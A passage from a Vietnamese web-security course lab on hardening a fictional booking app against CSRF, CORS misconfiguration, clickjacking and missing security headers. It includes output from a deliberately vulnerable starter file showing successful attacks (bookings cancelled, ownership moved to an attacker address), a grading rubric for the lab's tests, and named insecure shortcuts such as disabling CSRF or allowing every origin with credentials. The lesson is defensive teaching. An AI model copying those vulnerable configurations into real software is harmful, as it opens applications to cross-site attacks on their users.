  <li><strong>Tách CORS công khai khỏi Preflight <code>OPTIONS</code> nghiêm ngặt (Test #5):</strong> Ở tuyến công khai <code>GET /api/public/rooms</code>, trả <code>Access-Control-Allow-Origin: *</code> và <strong>không</strong> gắn <code>Access-Control-Allow-Credentials</code>. Với yêu cầu tiền kiểm (preflight) <code>OPTIONS</code>, chặn origin lạ bằng <code>403</code>, chặn phương thức ngoài danh sách như <code>PATCH</code> bằng <code>405</code>, chặn header lạ bằng <code>403</code>, và chỉ trả <code>204</code> kèm <code>Access-Control-Max-Age: 600</code> và đủ <code>Vary</code> khi hợp lệ.</li>
  <li><strong>Khoá cứng trang nhạy cảm chống Clickjacking (Test #6):</strong> Trên <code>GET /account/security</code> (và mọi tuyến mặc định), trả đồng thời <code>Content-Security-Policy</code> có <code>frame-ancestors &apos;none&apos;</code> và <code>X-Frame-Options: DENY</code>. Đồng thời chặn ngay yêu cầu mang <code>Sec-Fetch-Dest: iframe</code> tới <code>/account/security</code> hoặc <code>/api/bookings/transfer</code> với mã <code>403</code>.</li>
  <li><strong>Phân tách chính sách nhúng cho widget đối tác (Test #7):</strong> Trên tuyến chỉ-đọc <code>GET /embed/room-schedule</code>, trả <code>frame-ancestors &apos;self&apos; https://app.labflow.vn https://portal.fptu-club.vn</code>, không dùng dấu <code>*</code>, không dùng <code>X-Frame-Options: ALLOW-FROM</code> đã lỗi thời (và không gắn <code>X-Frame-Options: DENY</code> để đối tác nhúng đúng như thiết kế).</li>
  <li><strong>Cấu hình HSTS đúng chuẩn và xoá dấu vết công nghệ (Test #8):</strong> Xoá hoàn toàn <code>X-Powered-By</code> và <code>Server</code>, đặt <code>X-XSS-Protection: 0</code>, và chỉ gửi <code>Strict-Transport-Security: max-age=31536000; includeSubDomains</code> khi <code>isHttps === true</code> (bỏ qua trên HTTP thường theo RFC 6797).</li>
  <li><strong>Chặn đoán kiểu MIME khi tải tệp &amp; chặn rò token qua <code>Referer</code> (Test #9):</strong> Trên <code>GET /files/receipt</code>, gửi <code>X-Content-Type-Options: nosniff</code>, hạ các kiểu/đuôi chủ động (<code>HTML</code>, <code>SVG</code>, <code>JS</code>, <code>XML</code>) xuống <code>application/octet-stream</code> và ép <code>Content-Disposition: attachment; filename="..."</code>. Trên <code>GET /auth/reset-password</code>, siết thành <code>Referrer-Policy: no-referrer</code> và <code>Cache-Control: no-store</code>.</li>
  <li><strong>Giữ đủ bộ áo giáp header trên mọi tuyến — kể cả <code>404</code> (Test #10):</strong> Trả <code>Permissions-Policy: camera=(), microphone=(), geolocation=()</code>, <code>Cross-Origin-Opener-Policy: same-origin</code>, <code>Cross-Origin-Resource-Policy: same-origin</code> (hoặc <code>cross-origin</code> cho tuyến công khai/widget nhúng), <code>Cache-Control: no-store</code> trên tuyến nhạy cảm, và đảm bảo phản hồi <code>404 Not Found</code> vẫn giữ trọn bộ header bảo mật.</li>
</ol>

<h3>Mã khởi đầu — chạy và chứng kiến 10 lỗ hổng tầng trình duyệt đánh sập LabFlow</h3>
<p>Trước khi viết bất kỳ dòng vá lỗi nào, hãy chạy tệp khởi đầu cố ý cài sẵn lỗ hổng <code>chay/sec-5-5-lab/01-starter-lo-hong.mjs</code> để tận mắt thấy từng mũi tấn công vượt qua dễ dàng ra sao. Bộ định tuyến HTTP chạy trực tiếp trong RAM của Node.js nên chạy ổn định như nhau trên macOS, Windows, Linux và mọi máy CI khép kín không cần mở cổng mạng.</p>

<pre><code class="language-bash">node chay/sec-5-5-lab/01-starter-lo-hong.mjs</code></pre>

<div class="out">=== LAB 5 STARTER — KICH BAN TAN CONG TREN BAN LOI ===
[1] CSRF GET huy lich: status=200, bk-101.status=CANCELLED
[2] CSRF text/plain gia JSON: status=200, bk-102.owner=attacker@evil.example
[3] CORS phan chieu: evil-prefix ACAO=https://app.labflow.vn.evil.com ACAC=true | null ACAO=null Vary=THIEU
[4] Preflight mo toang: status=204, ACAO=https://evil-promo.example, Methods=GET, POST, PUT, PATCH, DELETE, OPTIONS
[5] Framing: /account/security XFO=THIEU CSP=THIEU | /embed CSP=THIEU
[6] Headers ban loi: X-Powered-By=Express 4.19.2 | HSTS=THIEU | nosniff=THIEU | receipt-CT=image/svg+xml
[7] Reset &amp; 404: reset Referrer-Policy=THIEU Cache=THIEU | 404 nosniff=THIEU</div>

<p>Mỗi dòng output ở trên đều tương ứng với một vết hở nghiêm trọng:</p>
<ul>
  <li><strong>Dòng [1]–[2]:</strong> Kẻ xấu huỷ gọn lịch phòng <code>bk-101</code> chỉ bằng một yêu cầu <code>GET</code> và cướp quyền chủ phòng <code>bk-102</code> sang <code>attacker@evil.example</code> nhờ form <code>text/plain</code> giả dạng JSON.</li>
  <li><strong>Dòng [3]–[4]:</strong> Tuyến lịch riêng tư phản chiếu nguyên xi cả <code>https://app.labflow.vn.evil.com</code> lẫn <code>Origin: null</code> kèm <code>Access-Control-Allow-Credentials: true</code> và thiếu <code>Vary: Origin</code>; còn <code>OPTIONS</code> thì mở toang cả <code>PATCH</code> cho tên miền lạ.</li>
  <li><strong>Dòng [5]:</strong> Cả <code>/account/security</code> lẫn <code>/embed/room-schedule</code> đều trống trơn header chống nhúng khung; đoạn JS frame-buster trên trang bảo mật bị <code>&lt;iframe sandbox="allow-forms"&gt;</code> vô hiệu hoá trong tích tắc.</li>
  <li><strong>Dòng [6]–[7]:</strong> Server khai báo <code>Express 4.19.2</code>, thiếu HSTS và <code>nosniff</code>, trả nguyên kiểu <code>image/svg+xml</code> do client khai trên biên nhận tải về, để hở <code>Referrer-Policy</code> và <code>Cache-Control</code> ở trang đặt lại mật khẩu, và làm rơi sạch header bảo mật khi trả <code>404</code>.</li>
</ul>

<div class="callout ok">
  <p><strong>Giải thích nhanh cú pháp JavaScript dùng trong lab:</strong></p>
  <ul>
    <li><code>new URL(url, &apos;https://api.labflow.vn&apos;)</code> tách an toàn đường dẫn tương đối như <code>/files/receipt?name=evil.svg</code> thành <code>.pathname</code> và <code>.searchParams</code> mà không cần cắt chuỗi thủ công dễ sai.</li>
    <li><code>crypto.timingSafeEqual(bufA, bufB)</code> so sánh hai đối tượng <code>Buffer</code> cùng độ dài trong thời gian hằng số (constant-time) để tránh lộ bí mật qua độ trễ phản hồi — hàm sẽ ném lỗi <code>RangeError</code> nếu khác độ dài nên phải luôn kiểm <code>bufA.length !== bufB.length</code> trước.</li>
    <li><code>import.meta.url === pathToFileURL(process.argv[1]).href</code> kiểm tra xem tệp đang được chạy trực tiếp (<code>node ten-tep.mjs</code>) hay được tệp test <code>import</code> vào, chạy đúng trên cả đường dẫn macOS/Linux lẫn Windows.</li>
  </ul>
</div>

<h3>Gợi ý theo 3 bậc — kẹt mới đọc tầng tiếp theo</h3>
<p>Hãy tự bắt tay viết <code>my-fix.mjs</code> từ tệp khởi đầu và ghi chú Bài 5.1–5.4 trước. Nếu vướng ở đoạn nào, mở dần từng bậc gợi ý bên dưới.</p>

<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">Bậc 1 · Kiến trúc</span>
    <span class="lz-t">Gom header vào một hàm gốc rồi mới bọc từng ranh giới</span>
    <span class="lz-d">Viết duy nhất một hàm <code>buildBaseHeaders(opts)</code> và gọi nó ở <strong>mọi</strong> nhánh trả về — kể cả <code>OPTIONS</code>, <code>401</code>, <code>403</code>, <code>404</code> và <code>405</code>. Khi mọi phản hồi đều mặc sẵn áo giáp nền, bạn mới chồng tiếp lớp kiểm CSRF, CORS và cờ nhúng khung theo route.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">Bậc 2 · Thứ tự chốt</span>
    <span class="lz-t">Đóng chặt theo nguyên tắc fail-closed từ bước rẻ tới bước mật mã</span>
    <span class="lz-d">Với mọi thao tác ghi: kiểm <code>Content-Type === &apos;application/json&apos;</code> (<code>415</code>) → chặn <code>Sec-Fetch-Site: cross-site</code> (<code>403</code>) → kiểm <code>Origin</code> chính xác nằm trong <code>ALLOWED_CORS_ORIGINS</code> (<code>403</code>) → so cookie <code>__Host-csrf</code> với header <code>X-CSRF-Token</code> và xác minh chữ ký HMAC bằng <code>timingSafeEqual</code> (<code>403</code>).</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">Bậc 3 · 4 điểm tinh tế</span>
    <span class="lz-t">Đừng bỏ sót 4 ca biên mà bộ test sẽ soi kỹ</span>
    <span class="lz-d">(1) Không gắn <code>X-Frame-Options</code> ở <code>/embed/room-schedule</code> để <code>frame-ancestors</code> cho đối tác nhúng trơn tru. (2) Không gửi HSTS khi <code>isHttps === false</code>. (3) Gửi <code>Vary: Origin</code> kể cả khi từ chối origin lạ. (4) Trong <code>safeDownloadContentType</code> phải kiểm cả kiểu MIME lẫn đuôi tên tệp.</span>
  </div>
</div>

<div class="pitfall co-tieu-de">
  <p><strong>Bẫy — Tưởng bật CORS chặt là hết cần chống CSRF, hoặc tưởng bật <code>SameSite=Lax</code> là đủ hết.</strong> Ngay cả khi CORS chặn <code>https://evil-promo.example</code> đọc phản hồi trả về, trình duyệt vẫn gửi đi yêu cầu <code>POST</code> đơn giản (simple request dạng <code>application/x-www-form-urlencoded</code> hoặc <code>text/plain</code>) mà không cần preflight — CORS chỉ chặn việc <em>đọc</em> kết quả sau khi yêu cầu đã tới máy chủ. Với cookie đã khai báo rõ <code>SameSite=Lax</code> như trong lab, trình duyệt không gắn cookie cho <code>POST</code> cross-site; nhưng cookie vẫn <em>đi kèm</em> nếu đó là cookie <code>SameSite=None</code>, cookie legacy chưa khai báo <code>SameSite</code>, hoặc yêu cầu đến từ tên miền phụ cùng site như <code>https://blog.labflow.vn</code> (cùng site nhưng khác origin). Hãy luôn nhớ: CORS kiểm soát thao tác <em>đọc</em>, còn <code>SameSite</code> + token CSRF + kiểm <code>Origin</code> chính xác mới là lớp bảo vệ thao tác <em>ghi</em>.</p>
</div>

<h3>Bảng tiêu chí chấm điểm (Rubric — tổng 10 điểm)</h3>
<p>Mỗi dòng dưới đây khớp 1-1 với một bài test tự động trong <code>chay/sec-5-5-lab/03-bo-test-cham-diem.mjs</code>. Để chấm bài trên tệp <code>my-fix.mjs</code> của bạn, hãy sửa khối <code>import</code> ở dòng 7–12 của <code>03-bo-test-cham-diem.mjs</code> (cụ thể là dòng 12):</p>

<pre><code class="language-javascript">// chay/sec-5-5-lab/03-bo-test-cham-diem.mjs (dong 7–12)
import {
  createHardenedBrowserShieldApp,
  signCsrfToken,
  verifyCsrfToken,
  timingSafeStringEqual,
} from &apos;./my-fix.mjs&apos;; // doi tu &apos;./02-loi-giai-va-chuan.mjs&apos;</code></pre>

<p>Sau đó chạy <code>node --test chay/sec-5-5-lab/03-bo-test-cham-diem.mjs</code> bằng trình chạy test tích hợp sẵn của Node.js. Trong đầu ra, mỗi dòng bắt đầu bằng <code>✔</code> là một bài test đạt (kèm thời gian chạy tính bằng mili-giây), dấu <code>✖</code> báo bài test trượt kèm chi tiết sai lệch, còn các dòng <code>ℹ</code> ở cuối là bảng tổng kết (<code>tests</code>, <code>pass</code>, <code>fail</code>, <code>duration_ms</code>). Mục tiêu là đạt trọn <strong>10/10</strong> không bỏ qua ca nào.</p>

<table>
  <thead>
    <tr><th>Test</th><th>Trụ cột &amp; Bài</th><th>Tiêu chí kiểm chứng</th><th>Điểm</th></tr>
  </thead>
  <tbody>
    <tr><td>#1</td><td>CSRF · 5.1</td><td><code>__Host-sid</code> đủ <code>HttpOnly; Secure; SameSite=Lax</code>; <code>GET /api/bookings/cancel</code> trả <code>405</code>; form giả cross-site bị chặn.</td><td>1,0</td></tr>
    <tr><td>#2</td><td>CSRF · 5.1</td><td><code>POST /api/bookings/transfer</code> với <code>Content-Type: text/plain</code> bị chặn <code>415</code>; chủ phòng không bị đổi.</td><td>1,0</td></tr>
    <tr><td>#3</td><td>CSRF · 5.1</td><td>Subdomain anh em cùng site (<code>blog.labflow.vn</code>) và token HMAC giả bị chặn <code>403</code>; so sánh constant-time chuẩn; yêu cầu SPA hợp lệ thành công <code>200</code>.</td><td>1,0</td></tr>
    <tr><td>#4</td><td>CORS · 5.2</td><td>Tuyến riêng tư <code>/api/me/bookings</code> từ chối origin lạ, <code>null</code>, giả tiền tố, lỗi dấu chấm regex và <code>http://</code> nhưng luôn có <code>Vary: Origin</code>; origin chuẩn được cấp <code>Allow-Origin</code> + <code>Allow-Credentials: true</code>.</td><td>1,0</td></tr>
    <tr><td>#5</td><td>CORS · 5.2</td><td>Tuyến công khai <code>/api/public/rooms</code> trả <code>*</code> không kèm credentials; <code>OPTIONS</code> chặn origin lạ (<code>403</code>), chặn method <code>PATCH</code> (<code>405</code>), duyệt preflight hợp lệ (<code>204</code> + <code>Max-Age: 600</code>).</td><td>1,0</td></tr>
    <tr><td>#6</td><td>Clickjacking · 5.3</td><td><code>/account/security</code> gửi <code>X-Frame-Options: DENY</code> và <code>CSP: frame-ancestors &apos;none&apos;</code>; yêu cầu <code>Sec-Fetch-Dest: iframe</code> nhận <code>403</code>.</td><td>1,0</td></tr>
    <tr><td>#7</td><td>Clickjacking · 5.3</td><td><code>/embed/room-schedule</code> gửi <code>frame-ancestors &apos;self&apos; https://app.labflow.vn https://portal.fptu-club.vn</code> không dùng <code>*</code> và không dùng <code>X-Frame-Options: ALLOW-FROM</code> lỗi thời.</td><td>1,0</td></tr>
    <tr><td>#8</td><td>Headers · 5.4</td><td>Gửi HSTS khi <code>isHttps === true</code> và bỏ qua trên HTTP thường; không lộ <code>X-Powered-By</code> và <code>Server</code>; đặt <code>X-XSS-Protection: 0</code>.</td><td>1,0</td></tr>
    <tr><td>#9</td><td>Headers · 5.4</td><td><code>/files/receipt</code> hạ SVG/HTML xuống <code>application/octet-stream</code> kèm <code>nosniff</code> và <code>attachment</code>; <code>/auth/reset-password</code> đặt <code>Referrer-Policy: no-referrer</code> và <code>Cache-Control: no-store</code>.</td><td>1,0</td></tr>
    <tr><td>#10</td><td>Headers · 5.4</td><td>Đủ <code>Permissions-Policy</code>, <code>COOP</code>, <code>CORP</code> và <code>Cache-Control: no-store</code>; phản hồi <code>404</code> vẫn giữ nguyên bộ áo giáp header.</td><td>1,0</td></tr>
    <tr><td colspan="3"><strong>Tổng cộng</strong></td><td><strong>10,0</strong></td></tr>
  </tbody>
</table>

<h3>Bên Spring Boot / Java: 4 lớp phòng thủ tầng trình duyệt tương đương trong cùng một sprint</h3>
<p>Nếu nhóm bạn triển khai LabFlow bằng Spring Boot 3 và Spring Security 6, mô hình phòng thủ giống hệt — chỉ khác cách nối cấu hình. Hãy chú ý cách Spring Security tách sạch chính sách nhúng khung theo route bằng hai bean <code>SecurityFilterChain</code> sắp thứ tự với <code>@Order</code> (đoạn này không chạy trong bài lab Node.js; cùng hành vi với bản vá LabFlow ở trên):</p>

<pre><code class="language-java">// Cau hinh minh hoa Spring Boot 3 / Spring Security 6 (khong chay trong lab Node.js)
@Configuration
@EnableWebSecurity
public class BrowserShieldSecurityConfig {

    // Chuoi 1: Widget nhung chi-doc cho doi tac voi danh sach trang frame-ancestors hep
    @Bean
    @Order(1)
    SecurityFilterChain embedWidgetChain(HttpSecurity http) throws Exception {
        return http
            .securityMatcher("/embed/room-schedule")
            .headers(headers -&gt; headers
                .frameOptions(frame -&gt; frame.disable())
                .contentSecurityPolicy(csp -&gt; csp.policyDirectives(
                    "default-src &apos;self&apos;; object-src &apos;none&apos;; base-uri &apos;self&apos;; "
                    + "frame-ancestors &apos;self&apos; https://app.labflow.vn https://portal.fptu-club.vn"))
                .contentTypeOptions(Customizer.withDefaults())
                .referrerPolicy(ref -&gt; ref.policy(ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN))
            )
            .authorizeHttpRequests(auth -&gt; auth.anyRequest().permitAll())
            .build();
    }

    // Chuoi 2: API chinh &amp; trang nhay cam (CSRF + CORS chinh xac + DENY khung + HSTS)
    @Bean
    @Order(2)
    SecurityFilterChain mainAppChain(HttpSecurity http) throws Exception {
        return http
            .cors(Customizer.withDefaults())
            .csrf(csrf -&gt; csrf
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
                .csrfTokenRequestHandler(new SpaCsrfTokenRequestHandler())
            )
            .headers(headers -&gt; headers
                .frameOptions(frame -&gt; frame.deny())
                .contentSecurityPolicy(csp -&gt; csp.policyDirectives(
                    "default-src &apos;self&apos;; object-src &apos;none&apos;; base-uri &apos;self&apos;; frame-ancestors &apos;none&apos;"))
                .httpStrictTransportSecurity(hsts -&gt; hsts
                    .includeSubDomains(true)
                    .maxAgeInSeconds(31536000))
                .contentTypeOptions(Customizer.withDefaults())
                .referrerPolicy(ref -&gt; ref.policy(ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN))
                .xssProtection(xss -&gt; xss.headerValue(XXssProtectionHeaderWriter.HeaderValue.DISABLED))
                .addHeaderWriter(new StaticHeadersWriter(
                    "Permissions-Policy", "camera=(), microphone=(), geolocation=()"))
            )
            // Luu y: bo qua .authorizeHttpRequests(...) o day — mau nay chi minh hoa
            // phan header/CSRF/CORS tang trinh duyet, chua phai cau hinh phan quyen day du
            .build();
    }

    @Bean
    CorsConfigurationSource corsConfigurationSource() {
        CorsConfiguration cfg = new CorsConfiguration();
        cfg.setAllowedOrigins(List.of("https://app.labflow.vn")); // khop chinh xac, khong dung "*"
        cfg.setAllowedMethods(List.of("GET", "POST", "DELETE"));
        cfg.setAllowedHeaders(List.of("Content-Type", "X-XSRF-TOKEN")); // header CSRF mac dinh cua Spring
        cfg.setAllowCredentials(true);
        cfg.setMaxAge(600L);

        UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
        source.registerCorsConfiguration("/api/me/**", cfg);
        source.registerCorsConfiguration("/api/bookings/**", cfg);
        return source;
    }
}</code></pre>

<div class="callout ok">
  <p><strong>Giải thích nhanh cú pháp Java &amp; Spring Security:</strong></p>
  <ul>
    <li><code>@Configuration</code> đánh dấu lớp chứa cấu hình Spring, <code>@Bean</code> đăng ký giá trị trả về của mỗi hàm vào container, còn <code>headers -&gt; headers...</code> là biểu thức lambda trong Java cấu hình theo DSL (ngôn ngữ cấu hình chuyên biệt) của Spring Security 6.</li>
    <li><code>@Order(1)</code> so với <code>@Order(2)</code> quy định thứ tự ưu tiên chuỗi lọc: Spring xét <code>@Order(1)</code> trước để <code>/embed/room-schedule</code> nhận chính sách <code>frame-ancestors</code> riêng rồi mọi tuyến còn lại mới rơi xuống chuỗi mặc định <code>@Order(2)</code>.</li>
    <li><strong>Vì sao Spring dùng <code>X-XSRF-TOKEN</code> còn lab Node dùng <code>X-CSRF-Token</code>?</strong> <code>X-XSRF-TOKEN</code> đơn thuần là tên header mặc định của Spring Security (đi cặp với cookie <code>XSRF-TOKEN</code>), còn lab Node đặt là <code>X-CSRF-Token</code>. Bạn hoàn toàn có thể đổi tên header của Spring (vd. <code>setHeaderName("X-CSRF-Token")</code>) — hai cách cấu hình tương đương nhau về mặt bảo mật.</li>
    <li><strong><code>SpaCsrfTokenRequestHandler</code> không có sẵn trong thư viện Spring:</strong> Như đã nhắc ở Bài 5.1, bạn phải tự chép lớp tuỳ biến khoảng 15 dòng này từ tài liệu chính thức Spring Security 6 cho SPA (và ghép thêm một filter để nạp token CSRF tải trễ).</li>
    <li><strong>Vì sao <code>mainAppChain</code> chưa có <code>authorizeHttpRequests</code>:</strong> Đoạn mã trên chỉ là mẫu minh hoạ gọn phần header bảo mật, CORS và CSRF, chưa phải cấu hình phân quyền đầy đủ cho production. Trên dự án thật, bạn cần thêm luật <code>authorizeHttpRequests(...)</code> và bật <code>server.forward-headers-strategy=framework</code> khi chạy sau Nginx giải mã TLS để Spring nhận biết HTTPS và phát HSTS.</li>
  </ul>
</div>

<div class="pitfall co-tieu-de">
  <p><strong>Bẫy — Hai đường tắt bên Spring Boot lặng lẽ mở toang lại lỗ hổng Chương 5.</strong> Thứ nhất, sao chép <code>.csrf(csrf -&gt; csrf.disable())</code> trong khi trình duyệt vẫn xác thực bằng cookie phiên sẽ tắt sạch lá chắn CSRF (chỉ tắt CSRF khi API xác thực hoàn toàn bằng token ngoài cookie như <code>Authorization: Bearer</code>). Thứ hai, khi Spring báo lỗi lúc khởi động vì đặt <code>setAllowedOrigins(List.of("*"))</code> cùng <code>setAllowCredentials(true)</code>, nhiều người vội đổi sang <code>setAllowedOriginPatterns(List.of("*"))</code> — thao tác này lách qua chốt chặn của Spring và phản chiếu mọi Origin kẻ tấn công kèm cookie!</p>
</div>

<h3>Góc thực tế: liên hệ sự cố thật, "nếu… thì sao" và ở công ty làm thế nào</h3>
<p>Mỗi yêu cầu trong bài lab này đều được đúc rút từ các sự cố và nghiên cứu có thật ngoài đời khi một trong bốn lá chắn trình duyệt bị bỏ quên:</p>
<ul>
  <li><strong>Sự cố CSRF trong lịch sử (Bài 5.1):</strong> Dave Goldsmith (Matasano Security) công bố lỗ hổng CSRF trên Netflix vào tháng 10/2006; lỗ hổng CSRF tạo bộ lọc chuyển tiếp thư trên Gmail được ghi nhận năm 2007; và William Zeller cùng Edward W. Felten (Đại học Princeton, 2008) chứng minh CSRF trên YouTube trong báo cáo nổi tiếng — từ đó trực tiếp thúc đẩy Barth, Jackson &amp; Mitchell (Đại học Stanford, 2008) đề xuất header <code>Origin</code>.</li>
  <li><strong>Cấu hình CORS sai trên diện rộng (Bài 5.2):</strong> James Kettle (PortSwigger Research, 2016) chỉ ra cách phản chiếu Origin và tin <code>Origin: null</code> làm lộ dữ liệu nhạy cảm trên các mục tiêu bug bounty, trong đó có sàn giao dịch tiền mã hoá; và nhóm Jianjun Chen cùng cộng sự (NDSS 2018) đo đạc cho thấy lỗi phản chiếu Origin cùng regex quên thoát dấu chấm tồn tại phổ biến trên các trang web thật.</li>
  <li><strong>Tiền lệ Clickjacking (Bài 5.3):</strong> Robert Hansen và Jeremiah Grossman đặt tên thuật ngữ "clickjacking" năm 2008 cùng lỗ hổng Adobe Flash Player Settings Manager (<code>CVE-2008-4503</code>), nối tiếp bởi sâu Twitter "Don&apos;t Click" tháng 2/2009 và các chiến dịch Facebook Likejacking năm 2010.</li>
  <li><strong>Hạ cấp giao thức &amp; HSTS (Bài 5.4):</strong> Moxie Marlinspike trình diễn công cụ <code>sslstrip</code> tại hội nghị Black Hat DC tháng 2/2009, chứng minh chuyển hướng 301 đơn thuần không chặn nổi kẻ ngồi cùng Wi-Fi công cộng chặn ngay gói HTTP đầu tiên — dẫn thẳng tới đặc tả RFC 6797 (HSTS) ra đời tháng 11/2012.</li>
</ul>

<div class="note-ct">
  <p><strong>Bài học từ một dự án sinh viên thật đang chạy production:</strong> Hai ghi nhận trong sổ lỗi nội bộ của một dự án sinh viên thật nối trực tiếp vào bài lab này. Thứ nhất (14/11/2026, phát hiện khi rà soát trên lab MinIO trước khi có dấu hiệu khai thác trên production): hai luồng ký sẵn URL tải tệp lên R2 ký nguyên <code>Content-Type</code> do client khai, khiến tệp nội dung chủ động HTML/SVG/JS có thể lọt lên bucket chung; bản sửa đưa mọi đường tải lên qua <code>safePresignContentType()</code> để hạ các kiểu/đuôi nguy hiểm xuống <code>application/octet-stream</code> (chính là logic hàm <code>safeDownloadContentType</code> ở Test #9). Thứ hai (15/11/2026, phát hiện khi đọc mã): một tuyến nội bộ <code>/role</code> so mã bí mật bằng toán tử <code>===</code> thay vì <code>crypto.timingSafeEqual</code> có kiểm độ dài byte trước — đúng thói quen so sánh thời gian hằng số ở hàm <code>timingSafeStringEqual</code> trong Test #3.</p>
</div>

<p><strong>Nếu… thì sao?</strong></p>
<ul>
  <li><em>Nếu app Express chạy sau Nginx trên VPS mà cả hai cùng gắn header CORS hoặc header bảo mật thì sao?</em> Trình duyệt sẽ nhận hai giá trị <code>Access-Control-Allow-Origin</code> trùng nhau và từ chối luôn yêu cầu hợp lệ. Hãy phân vai rõ một nơi phụ trách cho từng lớp header (xem thêm <a href="/courses/nginx">khoá Nginx</a> và sơ đồ phân vai ở Bài 5.4).</li>
  <li><em>Nếu bạn bật ngay <code>HSTS</code> kèm <code>includeSubDomains; preload</code> ngay ngày đầu ra mắt thì sao?</em> Mọi tên miền phụ cũ chưa có HTTPS (như trang quản trị thử nghiệm hay công cụ môn học cũ) sẽ lập tức bị trình duyệt khoá cứng không vào được, còn việc xin gỡ khỏi danh sách preload mất nhiều tháng. Hãy tăng dần: thử <code>max-age</code> ngắn trước, lên 1 năm, rồi mới thêm <code>includeSubDomains</code>.</li>
  <li><em>Nếu trang đăng nhập dùng cửa sổ bật lên (popup) Google OAuth trong khi toàn app bật <code>Cross-Origin-Opener-Policy: same-origin</code> thì sao?</em> COOP là chính sách áp <strong>theo từng tài liệu (per-document)</strong>, và chính sách của <strong>trang mở popup</strong> (trang SPA hoặc route HTML chứa nút đăng nhập OAuth) mới quyết định có cắt <code>window.opener</code> hay không — chỉ nới riêng một route callback trên <code>api.labflow.vn</code> (vốn khác origin với SPA) sẽ không giữ được <code>window.opener</code>. Hãy đặt <code>Cross-Origin-Opener-Policy: same-origin-allow-popups</code> trên trang SPA (hoặc route chứa nút đăng nhập) mở popup, trong khi giữ nguyên <code>same-origin</code> cho các tài liệu nhạy cảm khác.</li>
</ul>

<table>
  <thead>
    <tr><th>Cách làm CHƯA ĐỦ (lỗi hay gặp)</th><th>Vì sao vẫn thủng</th><th>Cách làm ĐÚNG chuẩn production</th></tr>
  </thead>
  <tbody>
    <tr><td>Chỉ bật cookie <code>SameSite=Lax</code></td><td>Vẫn hở trước subdomain anh em bị XSS (<code>same-site</code>) và tuyến <code>GET</code> đổi trạng thái (chỉ có thêm cửa sổ 2 phút Lax+POST nếu cookie chưa khai báo <code>SameSite</code> tường minh và trông vào mặc định Lax của Chrome)</td><td>Ghép <code>__Host-sid; SameSite=Lax</code> + ép <code>Content-Type: application/json</code> + <code>Sec-Fetch-Site</code> + <code>Origin</code> chính xác + token CSRF ký HMAC</td></tr>
    <tr><td>Đặt <code>cors({ origin: true, credentials: true })</code> bên Express</td><td>Phản chiếu nguyên xi mọi <code>Origin</code> kẻ xấu gửi lên kèm cho phép gửi cookie</td><td>So khớp chính xác trong danh sách trắng <code>Set</code> và luôn gửi kèm <code>Vary: Origin</code></td></tr>
    <tr><td>Chặn nhúng khung bằng JS <code>if (top !== self)</code></td><td>Bị <code>&lt;iframe sandbox="allow-forms"&gt;</code> vô hiệu hoá ngay lập tức</td><td>Gửi header HTTP <code>CSP: frame-ancestors &apos;none&apos;</code> + <code>X-Frame-Options: DENY</code> (+ kiểm <code>Sec-Fetch-Dest</code>)</td></tr>
    <tr><td>Viết <code>add_header</code> trong khối <code>server {}</code> Nginx mà quên <code>always</code></td><td>Rơi sạch header ở mã lỗi <code>404</code>/<code>500</code> và bị ghi đè mất nếu một khối <code>location {}</code> con thêm <code>add_header</code> khác</td><td>Đặt chung vào tệp snippet nạp ở từng <code>location</code> kèm từ khoá <code>always</code>, và kiểm cả trang <code>404</code> trong CI</td></tr>
    <tr><td>Đặt <code>X-XSS-Protection: 1; mode=block</code></td><td>Bộ lọc cũ đã khai tử; trên trình duyệt cũ từng gây lỗi rò rỉ thông tin ngược</td><td>Đặt <code>X-XSS-Protection: 0</code> và dựa vào <code>Content-Security-Policy</code> chặt (Bài 2.4)</td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de">
  <p><strong>Bẫy — Kiểm header xanh rì trên trang <code>200 OK</code> nhưng <code>404</code> và <code>500</code> lại đi ra "trần trụi".</strong> Trong Nginx, chỉ thị <code>add_header</code> mặc định chỉ áp cho một nhóm mã trạng thái nhất định (như 200, 204, 301, 302) nếu bạn không thêm từ khoá <code>always</code> ở cuối dòng. Chưa hết, chỉ cần viết thêm một dòng <code>add_header Cache-Control</code> bên trong khối <code>location</code> con là toàn bộ <code>add_header</code> ở khối <code>server</code> cha lập tức biến mất. Đó là lý do Test #10 cố tình gọi vào một đường dẫn không tồn tại để soi header của <code>404</code>.</p>
</div>

<h4>Ở công ty làm thế nào</h4>
<p>Ở đội ngũ thực tế, lớp bảo vệ tầng trình duyệt được chia vai rạch ròi giữa hạ tầng và mã ứng dụng, rồi khoá chặt trong CI để không ai vô tình làm tụt cấu hình:</p>
<ol>
  <li><strong>Bảng phân vai rõ ràng:</strong> Nginx / reverse proxy phụ trách TLS, chuyển hướng <code>301</code> HTTP→HTTPS, HSTS (có <code>always</code>) và ẩn <code>Server</code>; còn ứng dụng phụ trách token CSRF, cookie phiên, danh sách trắng CORS chính xác, <code>frame-ancestors</code> theo từng route và <code>Cache-Control: no-store</code> cho tuyến riêng tư.</li>
  <li><strong>Bộ test hồi quy tự động chạy trên mọi Pull Request:</strong> Test tích hợp (như <code>03-bo-test-cham-diem.mjs</code>) kiểm tra nguyên văn header trên cả <code>200</code> lẫn <code>404</code>, xác nhận origin CORS giả bị từ chối và mọi tuyến đổi trạng thái đều chặn được CSRF (<a href="/courses/testing">khoá Testing</a>, <a href="/courses/devsecops">khoá DevSecOps</a>).</li>
  <li><strong>Bước rà soát tự động sau deploy:</strong> Sau khi đẩy lên staging/production, một bước pipeline chạy <code>curl -sI</code> vào các điểm đầu cuối chính (trang chủ, API riêng tư, tuyến nhúng, tuyến tải tệp, trang 404) và báo đỏ bản phát hành nếu rơi mất bất kỳ header bắt buộc nào — quy trình bạn sẽ mở rộng tiếp ở <a href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">Bài 10.1</a> và <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>.</li>
</ol>

<h4>Phỏng vấn viên sẽ hỏi</h4>
<ul>
